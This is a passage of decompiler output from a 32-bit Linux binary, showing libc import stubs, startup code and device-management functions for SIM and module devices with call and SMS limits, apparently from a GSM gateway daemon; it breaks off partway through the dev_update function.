
/* FUNCTION _init @ 08048e90 */

int _init(EVP_PKEY_CTX *ctx)

{
  int iVar1;
  
  call_gmon_start();
  frame_dummy();
  iVar1 = __do_global_ctors_aux();
  return iVar1;
}



/* FUNCTION FUN_08048ea8 @ 08048ea8 */

void FUN_08048ea8(void)

{
  (*(code *)PTR_0806c0ec)();
  return;
}



/* FUNCTION abort @ 08048eb8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void abort(void)

{
  (*(code *)PTR_abort_0806c0f0)();
  return;
}



/* FUNCTION __errno_location @ 08048ec8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int * __errno_location(void)

{
  int *piVar1;
  
  piVar1 = (int *)(*(code *)PTR___errno_location_0806c0f4)();
  return piVar1;
}



/* FUNCTION inet_ntop @ 08048ed8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * inet_ntop(int __af,void *__cp,char *__buf,socklen_t __len)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_inet_ntop_0806c0f8)();
  return pcVar1;
}



/* FUNCTION sprintf @ 08048ee8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sprintf(char *__s,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_sprintf_0806c0fc)();
  return iVar1;
}



/* FUNCTION srand @ 08048ef8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srand(uint __seed)

{
  (*(code *)PTR_srand_0806c100)();
  return;
}



/* FUNCTION open @ 08048f08 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int open(char *__file,int __oflag,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_open_0806c104)();
  return iVar1;
}



/* FUNCTION connect @ 08048f18 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_0806c108)();
  return iVar1;
}



/* FUNCTION mmap @ 08048f28 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_mmap_0806c10c)();
  return pvVar1;
}



/* FUNCTION getpid @ 08048f38 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t getpid(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_getpid_0806c110)();
  return _Var1;
}



/* FUNCTION strerror @ 08048f48 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strerror(int __errnum)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strerror_0806c114)();
  return pcVar1;
}



/* FUNCTION getsockname @ 08048f58 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_getsockname_0806c118)();
  return iVar1;
}



/* FUNCTION __cxa_atexit @ 08048f68 */

void __cxa_atexit(void)

{
  (*(code *)PTR___cxa_atexit_0806c11c)();
  return;
}



/* FUNCTION random @ 08048f78 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long random(void)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_random_0806c120)();
  return lVar1;
}



/* FUNCTION signal @ 08048f88 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
  __sighandler_t p_Var1;
  
  p_Var1 = (__sighandler_t)(*(code *)PTR_signal_0806c124)();
  return p_Var1;
}



/* FUNCTION __gmon_start__ @ 08048f98 */

void __gmon_start__(void)

{
  (*(code *)PTR___gmon_start___0806c128)();
  return;
}



/* FUNCTION realloc @ 08048fa8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_realloc_0806c12c)();
  return pvVar1;
}



/* FUNCTION localtime @ 08048fb8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * localtime(time_t *__timer)

{
  tm *ptVar1;
  
  ptVar1 = (tm *)(*(code *)PTR_localtime_0806c130)();
  return ptVar1;
}



/* FUNCTION strchr @ 08048fc8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strchr(char *__s,int __c)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strchr_0806c134)();
  return pcVar1;
}



/* FUNCTION vsnprintf @ 08048fd8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_vsnprintf_0806c138)();
  return iVar1;
}



/* FUNCTION recv @ 08048fe8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recv_0806c13c)();
  return sVar1;
}



/* FUNCTION getenv @ 08048ff8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * getenv(char *__name)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_getenv_0806c140)();
  return pcVar1;
}



/* FUNCTION calloc @ 08049008 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * calloc(size_t __nmemb,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_calloc_0806c144)();
  return pvVar1;
}



/* FUNCTION strncpy @ 08049018 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strncpy(char *__dest,char *__src,size_t __n)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strncpy_0806c148)();
  return pcVar1;
}



/* FUNCTION write @ 08049028 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t write(int __fd,void *__buf,size_t __n)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_write_0806c14c)();
  return sVar1;
}



/* FUNCTION sendto @ 08049038 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendto_0806c150)();
  return sVar1;
}



/* FUNCTION listen @ 08049048 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int listen(int __fd,int __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_listen_0806c154)();
  return iVar1;
}



/* FUNCTION sendmsg @ 08049058 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendmsg(int __fd,msghdr *__message,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendmsg_0806c158)();
  return sVar1;
}



/* FUNCTION fgets @ 08049068 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_fgets_0806c15c)();
  return pcVar1;
}



/* FUNCTION memset @ 08049078 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memset(void *__s,int __c,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memset_0806c160)();
  return pvVar1;
}



/* FUNCTION setitimer @ 08049088 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setitimer(__itimer_which_t __which,itimerval *__new,itimerval *__old)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setitimer_0806c164)();
  return iVar1;
}



/* FUNCTION setsid @ 08049098 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t setsid(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_setsid_0806c168)();
  return _Var1;
}



/* FUNCTION __libc_start_main @ 080490a8 */

void __libc_start_main(void)

{
  (*(code *)PTR___libc_start_main_0806c16c)();
  return;
}



/* FUNCTION htons @ 080490b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_htons_0806c170)();
  return uVar1;
}



/* FUNCTION read @ 080490c8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_read_0806c174)();
  return sVar1;
}



/* FUNCTION perror @ 080490d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void perror(char *__s)

{
  (*(code *)PTR_perror_0806c178)();
  return;
}



/* FUNCTION gettimeofday @ 080490e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gettimeofday(timeval *__tv,__timezone_ptr_t __tz)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_gettimeofday_0806c17c)();
  return iVar1;
}



/* FUNCTION strtol @ 080490f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long strtol(char *__nptr,char **__endptr,int __base)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_strtol_0806c180)();
  return lVar1;
}



/* FUNCTION free @ 08049108 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void free(void *__ptr)

{
  (*(code *)PTR_free_0806c184)();
  return;
}



/* FUNCTION accept @ 08049118 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int accept(int __fd,sockaddr *__addr,socklen_t *__addr_len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_accept_0806c188)();
  return iVar1;
}



/* FUNCTION ioctl @ 08049128 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int ioctl(int __fd,ulong __request,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_ioctl_0806c18c)();
  return iVar1;
}



/* FUNCTION socket @ 08049138 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_socket_0806c190)();
  return iVar1;
}



/* FUNCTION dup2 @ 08049148 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int dup2(int __fd,int __fd2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_dup2_0806c194)();
  return iVar1;
}



/* FUNCTION getrlimit @ 08049158 */

/* WARNING: Enum "__rlimit_resource": Some values do not have unique names */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getrlimit(__rlimit_resource_t __resource,rlimit *__rlimits)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_getrlimit_0806c198)();
  return iVar1;
}



/* FUNCTION __ctype_b_loc @ 08049168 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ushort ** __ctype_b_loc(void)

{
  ushort **ppuVar1;
  
  ppuVar1 = (ushort **)(*(code *)PTR___ctype_b_loc_0806c19c)();
  return ppuVar1;
}



/* FUNCTION inet_aton @ 08049178 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int inet_aton(char *__cp,in_addr *__inp)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_inet_aton_0806c1a0)();
  return iVar1;
}



/* FUNCTION fclose @ 08049188 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fclose(FILE *__stream)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fclose_0806c1a4)();
  return iVar1;
}



/* FUNCTION ntohs @ 08049198 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t ntohs(uint16_t __netshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_ntohs_0806c1a8)();
  return uVar1;
}



/* FUNCTION fsync @ 080491a8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fsync(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fsync_0806c1ac)();
  return iVar1;
}



/* FUNCTION strtoul @ 080491b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ulong strtoul(char *__nptr,char **__endptr,int __base)

{
  ulong uVar1;
  
  uVar1 = (*(code *)PTR_strtoul_0806c1b0)();
  return uVar1;
}



/* FUNCTION fopen @ 080491c8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * fopen(char *__filename,char *__modes)

{
  FILE *pFVar1;
  
  pFVar1 = (FILE *)(*(code *)PTR_fopen_0806c1b4)();
  return pFVar1;
}



/* FUNCTION unlink @ 080491d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int unlink(char *__name)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_unlink_0806c1b8)();
  return iVar1;
}



/* FUNCTION strcpy @ 080491e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcpy(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcpy_0806c1bc)();
  return pcVar1;
}



/* FUNCTION printf @ 080491f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int printf(char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_printf_0806c1c0)();
  return iVar1;
}



/* FUNCTION chdir @ 08049208 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int chdir(char *__path)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_chdir_0806c1c4)();
  return iVar1;
}



/* FUNCTION bind @ 08049218 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_bind_0806c1c8)();
  return iVar1;
}



/* FUNCTION atol @ 08049228 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long atol(char *__nptr)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_atol_0806c1cc)();
  return lVar1;
}



/* FUNCTION atoi @ 08049238 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_atoi_0806c1d0)();
  return iVar1;
}



/* FUNCTION strcasecmp @ 08049248 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcasecmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strcasecmp_0806c1d4)();
  return iVar1;
}



/* FUNCTION srandom @ 08049258 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srandom(uint __seed)

{
  (*(code *)PTR_srandom_0806c1d8)();
  return;
}



/* FUNCTION close @ 08049268 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int close(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_close_0806c1dc)();
  return iVar1;
}



/* FUNCTION fwrite @ 08049278 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
  size_t sVar1;
  
  sVar1 = (*(code *)PTR_fwrite_0806c1e0)();
  return sVar1;
}



/* FUNCTION fprintf @ 08049288 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fprintf(FILE *__stream,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fprintf_0806c1e4)();
  return iVar1;
}



/* FUNCTION time @ 08049298 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

time_t time(time_t *__timer)

{
  time_t tVar1;
  
  tVar1 = (*(code *)PTR_time_0806c1e8)();
  return tVar1;
}



/* FUNCTION malloc @ 080492a8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_malloc_0806c1ec)();
  return pvVar1;
}



/* FUNCTION gethostname @ 080492b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gethostname(char *__name,size_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_gethostname_0806c1f0)();
  return iVar1;
}



/* FUNCTION setrlimit @ 080492c8 */

/* WARNING: Enum "__rlimit_resource": Some values do not have unique names */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setrlimit(__rlimit_resource_t __resource,rlimit *__rlimits)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setrlimit_0806c1f4)();
  return iVar1;
}



/* FUNCTION poll @ 080492d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_poll_0806c1f8)();
  return iVar1;
}



/* FUNCTION readlink @ 080492e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_readlink_0806c1fc)();
  return sVar1;
}



/* FUNCTION memmove @ 080492f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memmove(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memmove_0806c200)();
  return pvVar1;
}



/* FUNCTION strcat @ 08049308 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcat_0806c204)();
  return pcVar1;
}



/* FUNCTION send @ 08049318 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_send_0806c208)();
  return sVar1;
}



/* FUNCTION puts @ 08049328 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int puts(char *__s)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_puts_0806c20c)();
  return iVar1;
}



/* FUNCTION recvmsg @ 08049338 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvmsg(int __fd,msghdr *__message,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recvmsg_0806c210)();
  return sVar1;
}



/* FUNCTION fork @ 08049348 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t fork(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_fork_0806c214)();
  return _Var1;
}



/* FUNCTION setsockopt @ 08049358 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setsockopt_0806c218)();
  return iVar1;
}



/* FUNCTION sscanf @ 08049368 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_sscanf_0806c21c)();
  return iVar1;
}



/* FUNCTION __fxstat @ 08049378 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int __fxstat(int __ver,int __fildes,stat *__stat_buf)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR___fxstat_0806c220)();
  return iVar1;
}



/* FUNCTION htonl @ 08049388 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint32_t htonl(uint32_t __hostlong)

{
  uint32_t uVar1;
  
  uVar1 = (*(code *)PTR_htonl_0806c224)();
  return uVar1;
}



/* FUNCTION strncmp @ 08049398 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strncmp(char *__s1,char *__s2,size_t __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strncmp_0806c228)();
  return iVar1;
}



/* FUNCTION vfprintf @ 080493a8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vfprintf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_vfprintf_0806c22c)();
  return iVar1;
}



/* FUNCTION munmap @ 080493b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int munmap(void *__addr,size_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_munmap_0806c230)();
  return iVar1;
}



/* FUNCTION getsockopt @ 080493c8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_getsockopt_0806c234)();
  return iVar1;
}



/* FUNCTION snprintf @ 080493d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_snprintf_0806c238)();
  return iVar1;
}



/* FUNCTION strdup @ 080493e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strdup(char *__s)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strdup_0806c23c)();
  return pcVar1;
}



/* FUNCTION gethostbyname @ 080493f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

hostent * gethostbyname(char *__name)

{
  hostent *phVar1;
  
  phVar1 = (hostent *)(*(code *)PTR_gethostbyname_0806c240)();
  return phVar1;
}



/* FUNCTION recvfrom @ 08049408 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recvfrom_0806c244)();
  return sVar1;
}



/* FUNCTION strcmp @ 08049418 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strcmp_0806c248)();
  return iVar1;
}



/* FUNCTION setenv @ 08049428 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setenv(char *__name,char *__value,int __replace)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setenv_0806c24c)();
  return iVar1;
}



/* FUNCTION exit @ 08049438 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void exit(int __status)

{
  (*(code *)PTR_exit_0806c250)();
  return;
}



/* FUNCTION _start @ 08049450 */

void processEntry _start(undefined4 param_1,undefined4 param_2,undefined1 param_3)

{
  undefined1 auStack_4 [4];
  
  __libc_start_main(main,param_2,&param_3,__libc_csu_init,__libc_csu_fini,param_1,auStack_4);
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}



/* FUNCTION call_gmon_start @ 08049474 */

undefined4 call_gmon_start(void)

{
  undefined4 uStack_c;
  
  if (PTR___gmon_start___0806c0dc != (undefined *)0x0) {
    __gmon_start__();
  }
  return uStack_c;
}



/* FUNCTION __do_global_dtors_aux @ 080494a0 */

/* WARNING: Removing unreachable block (ram,0x080494c9) */
/* WARNING: Removing unreachable block (ram,0x080494d0) */

void __do_global_dtors_aux(void)

{
  if (completed_5791 == '\0') {
    completed_5791 = '\x01';
  }
  return;
}



/* FUNCTION frame_dummy @ 08049500 */

/* WARNING: Removing unreachable block (ram,0x08049518) */

void frame_dummy(void)

{
  return;
}



/* FUNCTION dev_create @ 08049524 */

undefined4 *
dev_create(undefined4 param_1,undefined4 param_2,undefined2 param_3,undefined2 param_4,
          undefined2 param_5,char param_6,char *param_7,uint param_8,undefined4 param_9,
          undefined4 param_10,undefined1 param_11,undefined1 param_12,undefined1 param_13,
          undefined1 param_14,undefined4 param_15,char *param_16)

{
  char *pcVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 *local_48;
  
  local_48 = malloc(0x40);
  if (local_48 == (undefined4 *)0x0) {
    logsyserr(0,"dev_create","dev.c",0x17);
    local_48 = (undefined4 *)0x0;
  }
  else {
    puVar4 = local_48;
    for (iVar3 = 0x10; iVar3 != 0; iVar3 = iVar3 + -1) {
      *puVar4 = 0;
      puVar4 = puVar4 + 1;
    }
    *local_48 = param_1;
    local_48[1] = param_2;
    *(undefined2 *)((int)local_48 + 10) = param_3;
    *(undefined2 *)(local_48 + 2) = param_4;
    *(undefined2 *)(local_48 + 3) = param_5;
    *(char *)((int)local_48 + 0xe) = param_6;
    pcVar1 = strdup(param_16);
    local_48[0xb] = pcVar1;
    local_48[7] = param_8 & 0xff;
    if (param_6 == '\x01') {
      if ((param_7 != (char *)0x0) && (*param_7 != '\0')) {
        pcVar1 = strdup(param_7);
        local_48[0xc] = pcVar1;
      }
      local_48[8] = param_9;
      local_48[9] = param_10;
      *(undefined1 *)(local_48 + 6) = param_11;
      *(undefined1 *)((int)local_48 + 0x19) = param_12;
      *(undefined1 *)((int)local_48 + 0x1a) = param_13;
      *(undefined1 *)((int)local_48 + 0x1b) = param_14;
      local_48[10] = param_15;
      uVar2 = create_datalist();
      local_48[0xe] = uVar2;
      if (local_48[0xe] == 0) {
        logsyserr(0,"dev_create","dev.c",0x2f);
        return (undefined4 *)0x0;
      }
      datalist_init(local_48[0xe]);
      uVar2 = _create_timer(1000,local_48,dev_schedule_update,"dev_schedule_update");
      local_48[0xf] = uVar2;
      start_timer(local_48[0xf],0xffffffff);
    }
  }
  return local_48;
}



/* FUNCTION dev_sch_destroy @ 0804974e */

void dev_sch_destroy(int param_1)

{
  void *__ptr;
  int local_c;
  
  local_c = datalist_first(*(undefined4 *)(param_1 + 0x38));
  while( true ) {
    if (local_c == 0) {
      return;
    }
    __ptr = (void *)datalist_itdata(local_c);
    if (__ptr == (void *)0x0) break;
    local_c = datalist_next(local_c);
    datalist_remove_data(*(undefined4 *)(param_1 + 0x38),__ptr);
    free(__ptr);
  }
  return;
}



/* FUNCTION dev_destroy @ 080497b1 */

void dev_destroy(int *param_1)

{
  int iVar1;
  undefined4 local_18;
  
  iVar1 = *param_1;
  cli_update(iVar1,param_1[1],*(undefined1 *)((int)param_1 + 0xe));
  if (*(char *)((int)param_1 + 0xe) == '\x01') {
    local_18 = *(undefined4 *)(iVar1 + 0xc);
  }
  else {
    local_18 = *(undefined4 *)(iVar1 + 0x10);
  }
  datalist_remove_data(local_18,param_1);
  if (param_1[0xb] != 0) {
    free((void *)param_1[0xb]);
  }
  if (param_1[0xc] != 0) {
    free((void *)param_1[0xc]);
  }
  dev_sch_destroy(param_1);
  free(param_1);
  return;
}



/* FUNCTION dev_update @ 0804985b */

undefined4
dev_update(int param_1,int param_2,short param_3,short param_4,short param_5,char param_6,
          char *param_7,byte param_8,int param_9,int param_10,char param_11,char param_12,
          char param_13,char param_14,int param_15,char *param_16)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  char *local_70;
  undefined4 local_6c;
  undefined4 local_68;
  int local_24;
  uint local_14;
  
  if (param_6 == '\x02') {
    local_70 = "Module";
  }
  else {
    local_70 = "SIM";
  }
  dlog(0,"dev_update","dev.c",0x5d,
       "dev update: gid=%d aid=%d id=%d type=%s key=%s lid=%d limit_t=%d limit_u=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d sms_limit=%d"
       ,param_3,param_4,param_2,local_70,param_16,param_5,param_9,param_10,(int)param_11,
       (int)param_12,(int)param_13,(int)param_14,param_15);
  if (param_6 == '\x01') {
    local_6c = *(undefined4 *)(param_1 + 0xc);
  }
  else {
    local_6c = *(undefined4 *)(param_1 + 0x10);
  }
  local_24 = datalist_first(local_6c);
  while( true ) {
    if (local_24 == 0) {
      iVar3 = dev_create(param_1,param_2,param_3,param_4,param_5,param_6,param_7,param_8,param_9,
                         param_10,param_11,param_12,param_13,param_14,param_15,param_16);
      if (iVar3 == 0) {
        local_68 = 0xffffffff;
      }
      else {
        datalist_append(local_6c,iVar3);
        local_68 = 0;
      }
      return local_68;
    }
    iVar3 = datalist_itdata(local_24);
    if ((iVar3 != 0) && (*(int *)(iVar3 + 4) == param_2)) break;
    local_24 = datalist_next(local_24);
  }
  local_14 = (uint)(*(short *)(iVar3 + 10) != param_3);
  *(short *)(iVar3 + 10) = param_3;
  if (*(short *)(iVar3 + 8) != param_4) {
    local_14 = local_14 + 1;
  }
  *(short *)(iVar3 + 8) = param_4;
  if (*(short *)(iVar3 + 0xc) != param_5) {
    local_14 = local_14 + 1;
  }
  *(short *)(iVar3 + 0xc) = param_5;
  if ((*(int *)(iVar3 + 0x2c) != 0) &&
     (iVar1 = strcmp(*(char **)(iVar3 + 0x2c),param_16), iVar1 != 0)) {
    local_14 = local_14 + 1;
  }
  if (*(int *)(iVar3 + 0x2c) != 0) {
    free(*(void **)(iVar3 + 0x2c));
  }
  pcVar2 = strdup(param_16);
  *(char **)(iVar3 + 0x2c) = pcVar2;
  if (param_6 == '\x01') {
    if ((param_7 == (char *)0x0) || (*param_7 == '\0')) {
      if (*(int *)(iVar3 + 0x30) != 0) {
        if (*(int *)(iVar3 + 0x30) != 0) {
          free(*(void **)(iVar3 + 0x30));
        }
        *(undefined4 *)(iVar3 + 0x30) = 0;
        local_14 = local_14 + 1;
      }
    }
    else if ((*(int *)(iVar3 + 0x30) == 0) ||
            (iVar1 = strcmp(*(char **)(iVar3 + 0x30),param_7), iVar1 != 0)) {
      if (*(int *)(iVar3 + 0x30) != 0) {
        free(*(void **)(iVar3 + 0x30));
      }
      pcVar2 = strdup(param_7);
      *(char **)(iVar3 + 0x30) = pcVar2;
      local_14 = local_14 + 1;
    }
    else {
    }
    if (*(int *)(iVar3 + 0x20) != param_9) {
      local_14 = local_14 + 1;
    }
    *(int *)(iVar3 + 0x20) = param_9;
    if (*(int *)(iVar3 + 0x24) != param_10) {
      local_14 = local_14 + 1;
    }
    *(int *)(iVar3 + 0x24) = param_10;
    if ((uint)param_8 != *(uint *)(iVar3 + 0x1c)) {
      local_14 = local_14 + 1;
    }
    *(uint *)(iVar3 + 0x1c) = (uint)param_8;
    if (*(int *)(iVar3 + 0x28) != param_15) {
